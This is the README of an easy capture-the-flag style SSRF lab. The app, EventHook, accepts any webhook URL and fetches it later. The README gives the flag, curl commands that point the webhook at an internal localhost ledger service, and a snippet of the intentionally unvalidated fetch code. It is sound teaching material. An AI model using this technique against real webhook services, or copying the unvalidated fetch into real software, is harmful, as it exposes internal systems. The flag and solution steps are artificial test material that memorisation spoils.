# Webhook SSRF (TOCTOU) — Easy

**Category:** 04-ssrf
**Stack:** Node.js / Express
**Difficulty:** Easy — zero validation on the registered webhook URL

## Objective

EventHook lets you register a webhook URL that gets called later when
an order completes. Register the internal ledger service as your
webhook, trigger the event, and read the result from the delivery log.

Flag: `FLAG{webhook_ssrf_no_validation_easy_ok}`

## How to Run

```bash
chmod +x run.sh
./run.sh   # port 12601
```

Visit: `http://localhost:12601`

## Real-World Context

Webhooks are one of the most common real SSRF sources precisely
because the request is *expected* to go to an arbitrary customer-
controlled server — that's the entire feature. The twist this category
hasn't covered yet: the fetch doesn't happen when you submit the URL,
it happens later, whenever the triggering event occurs. That gap in
time is structurally different from every other lab here, and it opens
up attack angles (see the next two tiers) that a purely synchronous
"paste a URL, get an immediate response" feature doesn't have.

## Tools to Use

- **Burp Suite** (Repeater) — register, trigger, then check the log
- **curl** — drive the whole flow directly

## Hints

1. Register the internal service's URL directly — there's no
   restriction on this tier at all.
2. `/trigger-event` performs the actual delivery.
3. `/delivery-log` shows you what came back — real webhook platforms
   (Stripe, GitHub, etc.) all have an equivalent debugging feature.

## Curl Hints

```bash
curl -s -X POST http://localhost:12601/register-webhook \
  --data-urlencode "url=http://localhost:19601/orders/internal-ledger"

curl -s -X POST http://localhost:12601/trigger-event

curl -s http://localhost:12601/delivery-log
```

## What's Actually Happening (read after solving)

```js
app.post('/register-webhook', (req, res) => {
  webhookUrl = url;   // 🚨 no validation at all
});
app.post('/trigger-event', async (req, res) => {
  const r = await fetch(webhookUrl);   // fetched for real, later
});
```

Same root cause as Lab 1 Easy — no restriction on the target — just
delivered on a delay instead of synchronously. That delay is the whole
point of this lab: the next two tiers show what becomes possible once
validation and use are separated in time.
